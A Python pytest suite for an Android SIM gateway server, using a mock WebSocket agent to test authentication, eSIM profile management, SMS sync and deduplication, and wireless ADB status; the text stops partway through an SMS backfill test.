"""End-to-end tests for android-sim-gateway server.

Run with:
    cd server && .venv/bin/pytest -q

The suite drives a real FastAPI app through Starlette's TestClient, with a mock
Android agent (speaking PROTOCOL.md v1 verbatim) connected over ``/ws/agent``.
No network access is required: outbound notification HTTP is mocked.
"""

from __future__ import annotations

import asyncio
import base64
import json
import os
import sys
import threading
import time
from typing import Any, Callable

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from starlette.testclient import TestClient  # noqa: E402

from app import notifications as notifications_mod  # noqa: E402
from app.ws_hub import AgentDisconnected  # noqa: E402
from app.main import create_app  # noqa: E402

ADMIN_PW = "test-admin-pw"
AGENT_TOKEN = "test-agent-token-0123456789"

ISDR_AID_SE0 = "A06573746B6D65FFFF4953442D522030"  # PROTOCOL.md example
ISDR_AID_SE1 = "A06573746B6D65FFFF4953442D522031"

SLOT0 = {
    "slot_index": 0,
    "sub_id": 2,
    "sim_state": "LOADED",
    "carrier": "T-Mobile",
    "iso": "us",
    # Phase 3: the modem reports the raw PLMN; MNC "240" must never be padded
    # to a different carrier (mnc240 = T-Mobile US).
    "mcc": "310",
    "mnc": "240",
    "network_type": "IWLAN",
    "is_vowifi": True,
    "has_omapi": True,
}
SLOT1 = {
    "slot_index": 1,
    "sub_id": 5,
    "sim_state": "LOADED",
    "carrier": "CMHK",
    "iso": "hk",
    "mcc": "454",
    "mnc": "12",
    "network_type": "LTE",
    "is_vowifi": False,
    "has_omapi": True,
}

DUAL_SE_PROFILES = {
    "slot_index": 0,
    "is_estk_dual_se": True,
    "ses": [
        {
            "se_index": 0,
            "isdr_aid": ISDR_AID_SE0,
            "eid": "89033023426710000000000000000001",
            "profiles": [
                {
                    "iccid": "8901260000000000001",
                    "state": "enabled",
                    "nickname": "1pSIM",
                    "provider_name": "T-Mobile",
                    "profile_name": "T-Mobile US",
                    "profile_class": "operational",
                },
                {
                    "iccid": "8901260000000000002",
                    "state": "disabled",
                    "nickname": "Lucky HK",
                    "provider_name": "Lucky Mobile",
                    "profile_name": "Lucky HK",
                    "profile_class": "operational",
                },
            ],
        },
        {
            "se_index": 1,
            "isdr_aid": ISDR_AID_SE1,
            "eid": "89033023426710000000000000000002",
            "profiles": [
                {
                    "iccid": "8901400000000000003",
                    "state": "disabled",
                    "nickname": "Giffgaff",
                    "provider_name": "Giffgaff",
                    "profile_name": "Giffgaff UK",
                    "profile_class": "operational",
                }
            ],
        },
    ],
}


# ===========================================================================
# Protocol-faithful mock agent
# ===========================================================================
class MockAgent:
    """Behaves like the Android agent: hello, status, ping, command handling."""

    def __init__(self, ws, *, dual_se_profiles: dict | None = None, sms_history: list | None = None):
        self.ws = ws
        self.dual_se_profiles = json.loads(json.dumps(dual_se_profiles or DUAL_SE_PROFILES))
        self.sms_history = sms_history or []
        self.commands: list[dict] = []
        self.received: list[dict] = []
        self._stop = threading.Event()
        self.thread: threading.Thread | None = None
        self._lock = threading.Lock()
        self.fail_next: dict[str, tuple[str, str]] = {}
        self.unknown_commands: set[str] = set()
        self.adb_wifi: dict[str, Any] = {
            "granted": True,
            "enabled": True,
            "ip": "192.168.1.20",
            "port": 37123,
            "ssid": "TestWiFi",
            "updated_at": int(time.time() * 1000),
            "window_remaining_secs": 0,
            "reason": None,
            "grant_command": "adb shell pm grant com.eligw.simgateway android.permission.WRITE_SECURE_SETTINGS",
        }
        self.adb_window_deadline: float | None = None
        self.adb_discover_port: int | None = 37123
        self.adb_discover_after_polls: int = 0
        self.fail_on_adb_close: tuple[str, str] | None = None

    # ---------------------------------------------------------------- send
    def send(self, msg_type: str, payload: dict | None = None, msg_id: str | None = None) -> None:
        frame = {"type": msg_type, "ts": int(time.time() * 1000), "payload": payload or {}}
        if msg_id:
            frame["id"] = msg_id
        self.ws.send_text(json.dumps(frame, ensure_ascii=False))

    def send_hello(self, **overrides) -> None:
        payload = {
            "device_id": "deadbeef",
            "model": "TESTMODEL",
            "market_name": "REDMI Note 15",
            "android_version": "16",
            "sdk_int": 36,
            "app_version": "0.1.0",
            "signing_sha1": "AABBCCDDEEFF00112233445566778899AABBCCDD",
            "battery_pct": 85,
            "charging": True,
            "slots": [SLOT0, SLOT1],
        }
        payload.update(overrides)
        self.send("hello", payload)

    def send_status(self, battery_pct: int = 84) -> None:
        self.send("status", {"battery_pct": battery_pct, "charging": False, "slots": [SLOT0, SLOT1]})

    def send_sms_received(self, address: str = "+15551234567", body: str = "Your verification code is 123456",
                          system_sms_id: int = 137, slot_index: int = 0, sub_id: int = 2) -> None:
        ts = int(time.time() * 1000)
        self.send("sms_received", {
            "slot_index": slot_index,
            "sub_id": sub_id,
            "address": address,
            "body": body,
            "received_at": ts,
            "system_sms_id": system_sms_id,
        })

    def send_call_state(self, state: str, *, number: str = "+15551234567",
                        slot_index: int | None = 0, sub_id: int | None = 2,
                        direction: str = "in", started_at: int | None = None) -> None:
        payload: dict[str, Any] = {
            "state": state,
            "number": number,
            "direction": direction,
        }
        if slot_index is not None:
            payload["slot_index"] = slot_index
        if sub_id is not None:
            payload["sub_id"] = sub_id
        if started_at is not None:
            payload["started_at"] = started_at
        self.send("call_state", payload)

    def start(self, hello: bool = True) -> "MockAgent":
        def loop():
            while not self._stop.is_set():
                try:
                    raw = self.ws.receive_text()
                except Exception:
                    return
                self.received.append(json.loads(raw))
                self._handle(json.loads(raw))
        self.thread = threading.Thread(target=loop, daemon=True)
        self.thread.start()
        if hello:
            self.send_hello()
        return self

    def stop(self) -> None:
        self._stop.set()
        try:
            self.ws.close()
        except Exception:
            pass

    def wait_commands(self, count: int = 1, timeout: float = 5.0) -> list[dict]:
        deadline = time.time() + timeout
        while time.time() < deadline:
            if len(self.commands) >= count:
                return self.commands
            time.sleep(0.02)
        raise AssertionError(f"expected {count} commands, got {len(self.commands)}: {self.received}")

    def commands_of(self, msg_type: str) -> list[dict]:
        return [c for c in self.commands if c.get("type") == msg_type]

    def clear_commands(self) -> None:
        with self._lock:
            self.commands.clear()

    # -------------------------------------------------------------- reply
    def _handle(self, frame: dict) -> None:
        msg_type = frame.get("type")
        if msg_type == "ping":
            self.send("pong")
            return
        if msg_type == "pong":
            return
        if msg_type not in {"get_status", "list_profiles", "enable_profile", "set_nickname",
                            "download_profile", "sync_sms", "send_sms",
                            "micro_data_ping", "dial_hangup",
                            "call_dial", "call_answer", "call_hangup", "get_call_state",
                            "get_adb_wifi", "set_wireless_adb"}:
            return
        with self._lock:
            self.commands.append(frame)
        req_id = frame.get("id")
        payload = frame.get("payload") or {}
        if msg_type in self.unknown_commands:
            self.send("response", {"ok": False, "error": f"unknown command: {msg_type}", "code": "UNKNOWN_COMMAND"}, msg_id=req_id)
            return
        if msg_type in self.fail_next:
            err, code = self.fail_next.pop(msg_type)
            self.send("response", {"ok": False, "error": err, "code": code}, msg_id=req_id)
            return
        try:
            data = getattr(self, f"_cmd_{msg_type}")(payload)
        except Exception as exc:  # pragma: no cover - defensive
            self.send("response", {"ok": False, "error": str(exc), "code": "AGENT_EXCEPTION"}, msg_id=req_id)
            return
        self.send("response", {"ok": True, "data": data}, msg_id=req_id)

    def _cmd_get_status(self, payload: dict) -> dict:
        return {"battery_pct": 77, "charging": True, "slots": [SLOT0, SLOT1]}

    def _cmd_list_profiles(self, payload: dict) -> dict:
        slot = payload.get("slot_index", 0)
        if slot == 1:
            return {
                "slot_index": 1,
                "is_estk_dual_se": False,
                "ses": [{
                    "se_index": 0,
                    "isdr_aid": ISDR_AID_SE0,
                    "eid": "89033023426710000000000000000009",
                    "profiles": [{
                        "iccid": "8901490000000000009", "state": "enabled", "nickname": None,
                        "provider_name": "CMHK", "profile_name": "CMHK", "profile_class": "operational",
                    }],
                }],
            }
        data = json.loads(json.dumps(self.dual_se_profiles))
        data["slot_index"] = slot
        return data

    def _cmd_enable_profile(self, payload: dict) -> dict:
        slot = payload["slot_index"]
        se_wanted = payload["se_index"]
        iccid = payload["iccid"]
        found = False
        for se in self.dual_se_profiles["ses"]:
            for prof in se["profiles"]:
                if prof["iccid"] == iccid and se["se_index"] == se_wanted:
                    found = True
                prof["state"] = "enabled" if (prof["iccid"] == iccid and se["se_index"] == se_wanted) else "disabled"
        assert found, "unknown iccid"
        assert any(p["state"] == "enabled" for se in self.dual_se_profiles["ses"] for p in se["profiles"]), \
            "protocol violation: zero enabled profiles"
        return {"slot_index": slot, "se_index": se_wanted, "iccid": iccid, "reconnected": True, "slots": [SLOT0, SLOT1]}

    def _cmd_set_nickname(self, payload: dict) -> dict:
        for se in self.dual_se_profiles["ses"]:
            for prof in se["profiles"]:
                if prof["iccid"] == payload["iccid"]:
                    prof["nickname"] = payload["nickname"]
        return {"updated": True}

    def _cmd_download_profile(self, payload: dict) -> dict:
        assert payload["activation_code"].startswith("LPA:")
        return {"downloaded": True, "iccid": "8901999999999999999"}

    def _cmd_sync_sms(self, payload: dict) -> dict:
        limit = max(1, min(500, int(payload.get("limit", 50))))
        since = max(0, int(payload.get("since_ts", 0) or 0))
        before_ts = max(0, int(payload.get("before_ts", 0) or 0))
        before_id = max(0, int(payload.get("before_id", 0) or 0))

        def _matches(m: dict) -> bool:
            ts = int(m["ts"])
            sid = int(m.get("system_sms_id") or 0)
            if ts < since:
                return False
            if before_ts <= 0:
                return True
            if before_id > 0:
                return ts < before_ts or (ts == before_ts and sid < before_id)
            return ts < before_ts

        matching = [m for m in self.sms_history if _matches(m)]
        # Mirror Android SmsHelper: query DATE DESC, _ID DESC, probe limit + 1, return ASC
        desc = sorted(
            matching,
            key=lambda m: (int(m["ts"]), int(m.get("system_sms_id") or 0)),
            reverse=True,
        )
        has_more = len(desc) > limit
        msgs = list(reversed(desc[:limit]))
        oldest_ts = int(msgs[0]["ts"]) if msgs else 0
        oldest_id = int(msgs[0].get("system_sms_id") or 0) if msgs else 0
        return {
            "messages": msgs,
            "has_more": has_more,
            "oldest_ts": oldest_ts,
            "oldest_id": oldest_id,
        }

    def _cmd_send_sms(self, payload: dict) -> dict:
        return {"sent": True, "slot_index": payload["slot_index"], "sub_id": 2 if payload["slot_index"] == 0 else 5, "parts": 1}

    def _cmd_micro_data_ping(self, payload: dict) -> dict:
        """PROTOCOL.md §8: one cellular HTTPS HEAD, 204 expected."""
        assert payload["url"].startswith(("http://", "https://")), payload
        assert int(payload["timeout_ms"]) > 0, payload
        slot = payload["slot_index"]
        return {
            "ok": True,
            "slot_index": slot,
            "sub_id": 2 if slot == 0 else 5,
            "http_status": 204,
            "elapsed_ms": 420,
            "url": payload["url"],
        }

    def _cmd_dial_hangup(self, payload: dict) -> dict:
        """PROTOCOL.md §9: place the call, ring, then hang up."""
        assert payload["to"], payload
        ring = int(payload["ring_secs"])
        assert 3 <= ring <= 30, "protocol clamps ring_secs to 3..30"
        slot = payload["slot_index"]
        return {
            "dialed": True,
            "hung_up": True,
            "slot_index": slot,
            "sub_id": 2 if slot == 0 else 5,
            "elapsed_ms": ring * 1000 + 150,
        }

    def _cmd_call_dial(self, payload: dict) -> dict:
        assert payload["to"], payload
        slot = payload["slot_index"]
        return {"dialed": True, "slot_index": slot, "sub_id": 2 if slot == 0 else 5}

    def _cmd_call_answer(self, payload: dict) -> dict:
        return {"answered": True}

    def _cmd_call_hangup(self, payload: dict) -> dict:
        return {"hung_up": True}

    def _cmd_get_call_state(self, payload: dict) -> dict:
        return {"state": "idle", "number": "", "slot_index": None, "sub_id": None, "direction": "unknown", "started_at": None}

    def _refresh_adb_window(self) -> dict[str, Any]:
        with self._lock:
            if self.adb_window_deadline is not None:
                rem = self.adb_window_deadline - time.monotonic()
                if rem <= 0:
                    self.adb_window_deadline = None
                    self.adb_wifi["enabled"] = False
                    self.adb_wifi["port"] = None
                    self.adb_wifi["window_remaining_secs"] = 0
                else:
                    self.adb_wifi["window_remaining_secs"] = max(1, int(round(rem)))
            else:
                self.adb_wifi["window_remaining_secs"] = int(self.adb_wifi.get("window_remaining_secs") or 0)
            return dict(self.adb_wifi)

    def _cmd_get_adb_wifi(self, payload: dict) -> dict:
        with self._lock:
            if (
                self.adb_wifi.get("enabled")
                and self.adb_wifi.get("port") is None
                and self.adb_discover_after_polls > 0
            ):
                self.adb_discover_after_polls -= 1
                if self.adb_discover_after_polls == 0 and self.adb_discover_port is not None:
                    self.adb_wifi["port"] = self.adb_discover_port
                    self.adb_wifi["updated_at"] = int(time.time() * 1000)
        return self._refresh_adb_window()

    def _cmd_set_wireless_adb(self, payload: dict) -> dict:
        enabled = bool(payload.get("enabled", False))
        rediscover = bool(payload.get("rediscover", True))
        ttl_seconds = max(0, int(payload.get("ttl_seconds", 0) or 0))
        if not enabled and self.fail_on_adb_close is not None:
            err, code = self.fail_on_adb_close
            self.fail_on_adb_close = None
            raise RuntimeError(f"{code}: {err}")
        with self._lock:
            if self.adb_wifi.get("granted", True):
                self.adb_wifi["enabled"] = enabled
                if not enabled:
                    self.adb_wifi["port"] = None
                    self.adb_window_deadline = None
                    self.adb_wifi["window_remaining_secs"] = 0
                else:
                    if ttl_seconds > 0:
                        self.adb_window_deadline = time.monotonic() + ttl_seconds
                        self.adb_wifi["window_remaining_secs"] = ttl_seconds
                    else:
                        self.adb_window_deadline = None
                        self.adb_wifi["window_remaining_secs"] = 0
                    if self.adb_wifi.get("port") is None and rediscover and self.adb_discover_after_polls <= 0:
                        self.adb_wifi["port"] = self.adb_discover_port
                self.adb_wifi["updated_at"] = int(time.time() * 1000)
        return self._refresh_adb_window()


# ===========================================================================
# Fixtures
# ===========================================================================
@pytest.fixture()
def app_factory(tmp_path, monkeypatch):
    apps = []

    def make(**kw):
        app = create_app(
            data_dir=str(tmp_path / "data"),
            db_path=str(tmp_path / "data" / "gateway.db"),
            admin_password=kw.pop("admin_password", ADMIN_PW),
            agent_token=kw.pop("agent_token", AGENT_TOKEN),
            enable_scheduler=kw.pop("enable_scheduler", False),
            testing=True,
            **kw,
        )
        apps.append(app)
        return app

    yield make
    for app in apps:
        app.state.keepalive.active_runs.clear()


@pytest.fixture()
def client(app_factory):
    app = app_factory()
    with TestClient(app) as c:
        yield c


@pytest.fixture()
def auth(client):
    res = client.post("/api/v1/auth/login", json={"password": ADMIN_PW})
    assert res.status_code == 200, res.text
    return client


@pytest.fixture()
def agent(client):
    with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
        mock = MockAgent(ws).start()
        deadline = time.time() + 5
        while time.time() < deadline:
            st = client.get("/api/v1/health").json()
            if st["agent_online"]:
                break
            time.sleep(0.02)
        yield mock
        mock.stop()


def _wait(cond: Callable[[], bool], timeout: float = 5.0, interval: float = 0.02) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if cond():
            return True
        time.sleep(interval)
    return cond()


# ===========================================================================
# 1. Health, static UI, auth
# ===========================================================================
class TestHealthAndUI:
    def test_health_is_public(self, client):
        res = client.get("/api/v1/health")
        assert res.status_code == 200
        body = res.json()
        assert body["ok"] is True
        assert body["db"]["journal_mode"] == "wal"
        assert body["agent_online"] is False

    def test_sqlite_wal_mode(self, client):
        db = client.app.state.db
        assert db.journal_mode() == "wal"

    def test_static_frontend_served(self, client):
        idx = client.get("/")
        assert idx.status_code == 200
        assert "Android SIM Gateway" in idx.text
        for asset in ("/static/app.js", "/static/style.css"):
            r = client.get(asset)
            assert r.status_code == 200
            assert len(r.content) > 1000
        assert client.get("/favicon.ico").status_code == 200
        js = client.get("/static/app.js").text
        for tab in ("overview", "esim", "sms", "calls", "automation", "audit"):
            assert f'data-tab="{tab}"' in idx.text
        assert "/ws/ui" in js

    def test_data_dir_contains_config_and_db(self, client):
        app = client.app
        cfg = app.state.config_path
        assert cfg.exists()
        assert oct(cfg.stat().st_mode)[-3:] == "600"
        assert app.state.db_path.exists()


class TestAuth:
    def test_unauthenticated_api_is_rejected(self, client):
        for path in ("/api/v1/status", "/api/v1/sms", "/api/v1/esim/profiles", "/api/v1/notifications",
                     "/api/v1/keepalive", "/api/v1/audit", "/api/v1/calls/status", "/api/v1/calls/logs"):
            res = client.get(path)
            assert res.status_code == 401, path
            assert res.json()["ok"] is False

    def test_wrong_password_rejected(self, client):
        res = client.post("/api/v1/auth/login", json={"password": "nope"})
        assert res.status_code == 401
        assert client.get("/api/v1/status").status_code == 401

    def test_login_sets_httponly_lax_cookie(self, client):
        res = client.post("/api/v1/auth/login", json={"password": ADMIN_PW})
        assert res.status_code == 200
        cookie = res.headers["set-cookie"]
        assert "HttpOnly" in cookie
        assert "SameSite=lax" in cookie.lower().replace("samesite=lax", "SameSite=lax")
        assert client.get("/api/v1/status").status_code == 200

    def test_session_endpoint(self, client):
        assert client.get("/api/v1/auth/session").json()["authenticated"] is False
        client.post("/api/v1/auth/login", json={"password": ADMIN_PW})
        body = client.get("/api/v1/auth/session").json()
        assert body["authenticated"] is True and body["username"] == "admin"

    def test_admin_token_header(self, client):
        res = client.get("/api/v1/status", headers={"X-Admin-Token": ADMIN_PW})
        assert res.status_code == 200
        res = client.get("/api/v1/status", headers={"X-Admin-Token": "bad"})
        assert res.status_code == 401

    def test_bearer_token(self, client):
        res = client.get("/api/v1/status", headers={"Authorization": f"Bearer {ADMIN_PW}"})
        assert res.status_code == 200

    def test_logout_revokes_session(self, client):
        client.post("/api/v1/auth/login", json={"password": ADMIN_PW})
        assert client.get("/api/v1/status").status_code == 200
        token_cookie = client.cookies.get("asgw_session")
        client.post("/api/v1/auth/logout")
        assert client.get("/api/v1/status").status_code == 401
        # Replaying the old cookie must also fail (revoked server-side).
        client.cookies.set("asgw_session", token_cookie)
        assert client.get("/api/v1/status").status_code == 401

    def test_forged_cookie_rejected(self, client):
        client.cookies.set("asgw_session", "forged.token")
        assert client.get("/api/v1/status").status_code == 401

    def test_login_throttled(self, client):
        for _ in range(client.app.state.auth.max_attempts):
            assert client.post("/api/v1/auth/login", json={"password": "bad"}).status_code == 401
        assert client.post("/api/v1/auth/login", json={"password": "bad"}).status_code == 429


class TestAgentAuth:
    def test_agent_rejected_without_token(self, client):
        with pytest.raises(Exception):
            with client.websocket_connect("/ws/agent") as ws:
                ws.receive_text()

    def test_agent_rejected_with_bad_token(self, client):
        with pytest.raises(Exception):
            with client.websocket_connect("/ws/agent?token=wrong") as ws:
                ws.receive_text()

    def test_agent_accepts_bearer_header(self, client):
        with client.websocket_connect("/ws/agent", headers={"Authorization": f"Bearer {AGENT_TOKEN}"}) as ws:
            agent = MockAgent(ws).start()
            assert _wait(lambda: client.get("/api/v1/health").json()["agent_online"])
            agent.stop()

    def test_ui_ws_requires_session(self, client):
        with pytest.raises(Exception):
            with client.websocket_connect("/ws/ui") as ws:
                ws.receive_text()


# ===========================================================================
# 2. Agent hello / status / heartbeat / presence
# ===========================================================================
class TestAgentPresence:
    def test_hello_updates_status(self, auth, agent):
        assert _wait(lambda: auth.get("/api/v1/status").json()["device"]["market_name"] == "REDMI Note 15")
        body = auth.get("/api/v1/status").json()
        assert body["agent_online"] is True
        assert body["device"]["device_id"] == "deadbeef"
        assert body["device"]["sdk_int"] == 36
        assert body["signing_sha1"] == "AABBCCDDEEFF00112233445566778899AABBCCDD"
        assert body["battery_pct"] == 85 and body["charging"] is True
        slot0 = body["slots"][0]
        assert slot0["is_vowifi"] is True and slot0["network_type"] == "IWLAN"
        assert slot0["has_omapi"] is True and slot0["carrier"] == "T-Mobile"
        assert body["slots"][1]["is_vowifi"] is False
        # Token masked by default, full value available for the eye toggle
        assert body["agent_endpoints"]["token"] == AGENT_TOKEN
        assert body["agent_endpoints"]["token_masked"] != AGENT_TOKEN
        assert "/ws/agent?token=" in body["agent_endpoints"]["ws_url"]

    def test_status_message_updates_battery(self, auth, agent):
        agent.send_status(battery_pct=39)
        assert _wait(lambda: auth.get("/api/v1/status").json()["battery_pct"] == 39)

    def test_ping_gets_pong(self, auth, agent):
        agent.clear_commands()
        agent.send("ping")
        assert _wait(lambda: any(m["type"] == "pong" for m in agent.received))
        pong = [m for m in agent.received if m["type"] == "pong"][-1]
        assert "ts" in pong and pong["payload"] == {}

    def test_agent_disconnect_marks_offline(self, client):
        ws = client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}")
        mock = MockAgent(ws.__enter__()).start()
        assert _wait(lambda: client.get("/api/v1/health").json()["agent_online"])
        mock.stop()
        ws.__exit__(None, None, None)
        assert _wait(lambda: client.get("/api/v1/health").json()["agent_online"] is False)

    def test_status_refresh_calls_agent_get_status(self, auth, agent):
        agent.clear_commands()
        res = auth.post("/api/v1/status/refresh")
        assert res.status_code == 200, res.text
        assert res.json()["data"]["battery_pct"] == 77
        assert [c["type"] for c in agent.commands] == ["get_status"]
        assert agent.commands[0]["payload"] == {}
        assert auth.get("/api/v1/status").json()["battery_pct"] == 77


# ===========================================================================
# 3. RPC round-trips
# ===========================================================================
class TestEsimRpc:
    def test_list_profiles_dual_se(self, auth, agent):
        agent.clear_commands()
        res = auth.get("/api/v1/esim/profiles?slot_index=0")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["is_estk_dual_se"] is True
        assert [se["se_index"] for se in body["ses"]] == [0, 1]
        assert body["ses"][0]["isdr_aid"] == ISDR_AID_SE0
        assert body["ses"][1]["isdr_aid"] == ISDR_AID_SE1
        assert body["ses"][0]["eid"].startswith("89033023")
        assert len(body["ses"][0]["profiles"]) == 2
        assert body["ses"][0]["profiles"][0]["nickname"] == "1pSIM"
        cmd = agent.commands_of("list_profiles")[0]
        assert cmd["payload"] == {"slot_index": 0}
        assert isinstance(cmd["id"], str) and len(cmd["id"]) == 36  # UUID correlation

    def test_profiles_cached_in_sqlite(self, auth, agent):
        auth.get("/api/v1/esim/profiles?slot_index=0")
        db = auth.app.state.db
        rows = db.query("SELECT iccid, nickname, state, se_index FROM esim_profiles WHERE slot_index=0 ORDER BY se_index, iccid")
        assert len(rows) == 3
        assert rows[0]["nickname"] == "1pSIM"
        # refresh=False served from cache without touching the agent
        agent.clear_commands()
        cached = auth.get("/api/v1/esim/profiles?slot_index=0&refresh=false").json()
        assert cached["cached"] is True and len(cached["ses"]) == 2
        assert agent.commands == []

    def test_profiles_falls_back_to_cache_when_offline(self, auth):
        # nothing cached yet → 503
        res = auth.get("/api/v1/esim/profiles?slot_index=1")
        assert res.status_code == 503
        assert res.json()["code"] == "AGENT_OFFLINE"

    def test_enable_profile(self, auth, agent):
        auth.get("/api/v1/esim/profiles?slot_index=0")
        agent.clear_commands()
        res = auth.post("/api/v1/esim/enable", json={"slot_index": 0, "se_index": 1, "iccid": "8901400000000000003"})
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["data"]["reconnected"] is True
        cmd = agent.commands_of("enable_profile")[0]
        assert cmd["payload"] == {"slot_index": 0, "se_index": 1, "iccid": "8901400000000000003"}
        assert isinstance(cmd["id"], str)
        # Agent never leaves zero enabled profiles
        states = [p["state"] for se in agent.dual_se_profiles["ses"] for p in se["profiles"]]
        assert states.count("enabled") == 1
        # audit written + cache state updated
        audit = auth.get("/api/v1/audit?category=esim").json()
        assert audit["events"][0]["action"] == "enable_profile"
        assert audit["events"][0]["iccid"] == "8901400000000000003"
        assert audit["events"][0]["slot_index"] == 0
        cached = auth.get("/api/v1/esim/profiles?slot_index=0&refresh=false").json()
        enabled = [p["iccid"] for se in cached["ses"] for p in se["profiles"] if p["state"] == "enabled"]
        assert enabled == ["8901400000000000003"]

    def test_enable_profile_agent_error(self, auth, agent):
        agent.fail_next["enable_profile"] = ("SWITCH_BUSY: OMAPI session busy", "OMAPI_DENIED")
        res = auth.post("/api/v1/esim/enable", json={"slot_index": 0, "se_index": 0, "iccid": "8901260000000000002"})
        assert res.status_code == 502
        body = res.json()
        assert body["code"] == "OMAPI_DENIED"
        assert "SWITCH_BUSY" in body["error"]
        audit = auth.get("/api/v1/audit?category=esim").json()["events"]
        assert audit[0]["status"] == "failed"

    def test_set_nickname(self, auth, agent):
        res = auth.post("/api/v1/esim/nickname", json={
            "slot_index": 0, "se_index": 0, "iccid": "8901260000000000001", "nickname": "T-Mo Cheap",
        })
        assert res.status_code == 200
        assert res.json()["data"] == {"updated": True}
        cmd = agent.commands_of("set_nickname")[0]
        assert cmd["payload"]["nickname"] == "T-Mo Cheap"
        assert agent.dual_se_profiles["ses"][0]["profiles"][0]["nickname"] == "T-Mo Cheap"

    def test_download_profile(self, auth, agent):
        res = auth.post("/api/v1/esim/download", json={
            "slot_index": 0, "se_index": 0,
            "activation_code": "LPA:1$smdp.example.com$MATCHING-ID",
            "confirmation_code": "",
        })
        assert res.status_code == 200
        assert res.json()["data"] == {"downloaded": True, "iccid": "8901999999999999999"}
        cmd = agent.commands_of("download_profile")[0]
        assert cmd["payload"]["activation_code"] == "LPA:1$smdp.example.com$MATCHING-ID"

    def test_download_rejects_bad_activation_code(self, auth, agent):
        res = auth.post("/api/v1/esim/download", json={
            "slot_index": 0, "se_index": 0, "activation_code": "not-an-lpa", "confirmation_code": "",
        })
        assert res.status_code == 422

    def test_invalid_slot_rejected(self, auth, agent):
        assert auth.get("/api/v1/esim/profiles?slot_index=5").status_code == 422
        assert auth.post("/api/v1/esim/enable", json={"slot_index": 3, "se_index": 0, "iccid": "x"}).status_code == 422


class TestSmsRpc:
    def test_sms_received_persisted_and_pushed(self, auth, agent):
        with auth.websocket_connect("/ws/ui") as ui:
            ui.receive_json()  # initial snapshot
            agent.send_sms_received()
            evt = ui.receive_json()
            assert evt["type"] == "sms_received"
            assert evt["payload"]["address"] == "+15551234567"
            assert evt["payload"]["body"].endswith("123456")
        msgs = auth.get("/api/v1/sms").json()
        assert msgs["total"] == 1
        m = msgs["messages"][0]
        assert m["direction"] == "in" and m["system_sms_id"] == 137 and m["slot_index"] == 0

    def test_sms_received_deduplicated(self, auth, agent):
        agent.send_sms_received(system_sms_id=200)
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        agent.send_sms_received(system_sms_id=200)  # same broadcast again
        time.sleep(0.2)
        assert auth.get("/api/v1/sms").json()["total"] == 1

    def test_sms_dedupe_tolerates_missing_system_id(self, auth, agent):
        agent.send("sms_received", {"slot_index": 0, "address": "+100", "body": "same", "received_at": int(time.time() * 1000)})
        agent.send("sms_received", {"slot_index": 0, "address": "+100", "body": "same", "received_at": int(time.time() * 1000)})
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        time.sleep(0.2)
        assert auth.get("/api/v1/sms").json()["total"] == 1

    def test_sync_sms_merges_history(self, auth, agent):
        now = int(time.time() * 1000)
        agent.sms_history = [
            {"system_sms_id": 136, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15551234567", "body": "Hello", "ts": now - 60_000},
            {"system_sms_id": 135, "direction": "in", "slot_index": 1, "sub_id": 5,
             "address": "+85290000000", "body": "香港验证码 8888", "ts": now - 120_000},
        ]
        agent.clear_commands()
        res = auth.post("/api/v1/sms/sync", json={"limit": 50, "since_ts": 0})
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["inserted"] == 2 and body["fetched"] == 2
        assert body["pages"] == 1 and body["has_more"] is False
        cmd = agent.commands_of("sync_sms")[0]
        assert cmd["payload"]["limit"] == 50
        assert "since_ts" in cmd["payload"]
        assert cmd["payload"]["before_ts"] == 0
        msgs = auth.get("/api/v1/sms").json()
        assert msgs["total"] == 2
        # second sync is idempotent
        res2 = auth.post("/api/v1/sms/sync", json={"limit": 50, "since_ts": 0}).json()
        assert res2["inserted"] == 0 and res2["fetched"] == 2 and res2["pages"] == 1

    def test_sync_sms_before_ts_single_page_passthrough(self, auth, agent):
        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": i, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": f"+1555000{i}", "body": f"msg {i}", "ts": base + i * 100_000}
            for i in range(1, 6)
        ]
        # Incremental sync pulls newest 2 messages (ids 4, 5)
        first = auth.post("/api/v1/sms/sync", json={"limit": 2, "since_ts": 0}).json()
        assert first["inserted"] == 2 and first["has_more"] is True

        agent.clear_commands()
        # Explicit before_ts=ts(4) pulls older page [2, 3] without MAX(ts)-60s blocking it
        second = auth.post("/api/v1/sms/sync", json={"limit": 2, "since_ts": 0, "before_ts": base + 400_000})
        assert second.status_code == 200, second.text
        body = second.json()
        assert body["inserted"] == 2 and body["fetched"] == 2
        assert body["pages"] == 1 and body["has_more"] is True and body["since_ts"] == 0
        cmd = agent.commands_of("sync_sms")[0]
        assert cmd["payload"] == {"limit": 2, "since_ts": 0, "before_ts": base + 400_000, "before_id": 0}
        assert body["next_before_ts"] == base + 200_000
        assert body["next_before_id"] == 2
        assert auth.get("/api/v1/sms").json()["total"] == 4
        # Single-page before_ts requests log backfill wording and final cursor
        audits = [e for e in auth.get("/api/v1/audit?category=sms").json()["events"] if e["action"] == "sync_sms"]
        assert audits[0]["message"].startswith("回补历史短信")
        assert f"next_before_ts={base + 200_000}" in (audits[0]["detail"] or "")
        assert "next_before_id=2" in (audits[0]["detail"] or "")

    def test_sync_sms_backfill_full_pages_backwards_and_single_audit(self, auth, agent):
        base = 1_796_000_000_000
        agent.sms_history = [
            {"system_sms_id": i, "direction": "in", "slot_index": i % 2, "sub_id": 2 if i % 2 == 0 else 5,
             "address": f"+1555000{i}", "body": f"hist {i}", "ts": base + i * 100_000}
            for i in range(1, 6)
        ]
        # Seed newest 2 first — normal sync can never pull ids 1..3
        auth.post("/api/v1/sms/sync", json={"limit": 2, "since_ts": 0})
        assert auth.get("/api/v1/sms").json()["total"] == 2

        agent.clear_commands()
        res = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True})
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["inserted"] == 3
        assert body["fetched"] == 5
        assert body["pages"] == 3
        assert body["has_more"] is False
        assert body["since_ts"] == 0

        cmds = agent.commands_of("sync_sms")
